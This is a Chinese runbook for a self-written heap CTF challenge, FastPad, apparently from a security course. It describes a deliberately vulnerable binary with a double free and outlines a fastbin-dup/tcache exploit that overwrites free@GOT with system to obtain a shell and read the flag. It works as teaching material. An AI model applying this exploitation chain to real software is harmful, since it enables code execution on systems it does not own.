# RUNBOOK — FastPad（2B 额外自拟堆题）

本章题目的完整复现步骤。所有命令均在 **WSL Ubuntu 22.04** 中执行（glibc 2.35、gcc 11.4.0、pwntools 4.15.1），工作目录为
`/mnt/f/软件系统与安全/_exp2_work/2b_extra`（Windows 侧 `F:\软件系统与安全\_exp2_work\2b_extra`）。

## 0. 目录结构

```
2b_extra/
├── src/
│   ├── challenge/
│   │   ├── fastpad.c        # 题目源码（菜单式便签程序）
│   │   ├── Makefile         # 编译规则
│   │   ├── fastpad          # 已编译二进制（-O0 -g -no-pie -fno-stack-protector -z noexecstack）
│   │   ├── flag.txt         # 自拟 flag
│   │   ├── libc.so.6        # 编译机 libc 2.35（供 exp 解析 printf/system 偏移）
│   │   ├── build.sh         # 编译 + 检查脚本
│   │   └── probe.py         # 打印 checksec/关键符号/偏移
│   └── exp/
│       ├── exp.py           # pwntools 解题脚本
│       └── run_exp.sh       # 运行 exp
├── assets/
│   ├── run_exp.log          # 单次完整运行的真实终端输出
│   ├── run_stability.log    # 连续 6 次运行稳定性测试
│   └── run_checksec.log     # checksec / 符号 / 编译信息
├── section_extra.md         # 报告第 4 章正文
├── notes_extra.md           # 给 lead 的说明
└── gen_logs.sh              # 一键重新生成上述三个日志
```

## 1. 环境要求

| 项 | 要求 |
| --- | --- |
| 系统 | Ubuntu 22.04（glibc 2.35） |
| 编译器 | gcc 11（`-O0` 可用即可） |
| 调试/分析 | gdb、objdump、readelf（可选） |
| Python | `/usr/bin/python3` + pwntools 4.15.1 |
| 其他 | 不需要联网 |

检查环境：

```bash
wsl -d Ubuntu-22.04 -- bash -lc "ldd --version | head -1 && gcc --version | head -1 && python3 -c 'import pwn; print(pwn.__file__)'"
```

## 2. 编译题目

```bash
cd /mnt/f/软件系统与安全/_exp2_work/2b_extra/src/challenge
gcc -O0 -g -no-pie -fno-stack-protector -z noexecstack -o fastpad fastpad.c
# 复制编译机 libc 供 exp 使用
cp /lib/x86_64-linux-gnu/libc.so.6 ./libc.so.6
```

或直接执行 `bash build.sh`（同时打印 checksec、符号与 libc 偏移）。

确认保护（真实输出）：

```
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
Debuginfo:  Yes
```

关键符号：`notes = 0x4040a0`（16 字节对齐）、`sizes = 0x4041a0`、`printf@GOT = 0x404038`、`free@GOT = 0x404018`。
libc 偏移：`printf = 0x606f0`、`system = 0x50d70`（不同小版本 libc 可能不同，用 `probe.py` 核对）。

## 3. 手工验证程序

```bash
cd /mnt/f/软件系统与安全/_exp2_work/2b_extra/src/challenge
./fastpad
# 输入 1 -> index 0 -> size 32 -> 内容（32 字节）
# 输入 3 -> index 0 可以看到内容
# 输入 4 -> index 0 删除；再次 4 -> index 0 仍然成功（double free 漏洞）
# 输入 5 退出
```

## 4. 运行参考 exp

```bash
cd /mnt/f/软件系统与安全/_exp2_work/2b_extra/src/exp
python3 exp.py
```

预期输出（真实日志见 `assets/run_exp.log`）：

```
[*] A (idx7) = 0x51285b0
[*] B (idx8) = 0x5128620
[*] gap B-A  = 0x70
[*] tcache[0x70] is now full (7/7)
[*] fastbin[0x70] = A -> B -> A
[*] tcache drained, tcache count = 0
[*] A returned; A->next poisoned -> 0x4040a0 (protected)
[*] malloc() returned &notes[0] = 0x4040a0
[*] printf@GOT = 0x740edf8606f0
[*] libc base   = 0x740edf800000
[*] system      = 0x740edf850d70
flag{FastPad_fastbin_dup_tcache_stash_GOT_2b_extra}
```

（堆地址、libc 地址每次运行都会变化，属正常现象；能打印出 flag 即成功。）

## 5. 稳定性测试

```bash
# 连续运行 6 次，统计成功率（ASLR 默认开启）
bash /mnt/f/软件系统与安全/_exp2_work/2b_extra/gen_logs.sh
```

预期最后一行：`ALL LOGS DONE: 6/6 stability runs passed`，汇总写在 `assets/run_stability.log` 末尾。
本次实测：6/6 成功。

## 6. 重新生成证据日志

```bash
bash /mnt/f/软件系统与安全/_exp2_work/2b_extra/gen_logs.sh
```

会覆盖 `assets/run_exp.log`、`assets/run_stability.log`、`assets/run_checksec.log`。报告里引用的 png 由 lead 按同名 log 渲染。

## 7. 常见问题与解决（本次实际踩到的坑）

| 现象 | 原因 | 解决 |
| --- | --- | --- |
| exp 卡在 create 的 `content:` 后面 | 程序用 `readn()` 读满 size 字节，exp 发送的 content 长度不足 | content 一律 `.ljust(size, b'\x00')` |
| exp 在 `delete` 处卡住（拿到 shell 前后） | `free@GOT` 已被改成 `system`，`free("/bin/sh")` 起 shell 后等待输入，程序自己的 "deleted" 提示不会先打印 | 发送 delete 的下标后直接发送 `cat flag.txt; exit`，再 `recvall()` |
| 出现 `free(): double free detected in tcache 2` | tcache 未满就重复 free，走了 tcache 的重复检测 | 先 free 7 个同 size chunk 填满 tcache，再 free(A)/free(B)/free(A) |
| 出现 `malloc(): memory corruption (fast)` | 直接把 malloc 引到 fastbin 分支的非法地址（fastbin 会检查 size） | 本题的任意分配走 tcache 链（只检查对齐），不伪造 fastbin size |
| 路径含中文导致命令报错 | WSL/`bash -lc` 的嵌套引号问题 | 用本目录的 `*.sh` 脚本执行，避免在命令行里嵌套引号 |

## 8. 时间与环境备注

- 全部操作在 Windows 侧用 `wsl -d Ubuntu-22.04 -- bash '<脚本路径>'` 触发，脚本内部自行 `cd` 到含中文的路径，因而不需要处理嵌套引号。
- 全程不需要联网、不需要 `apt install`。
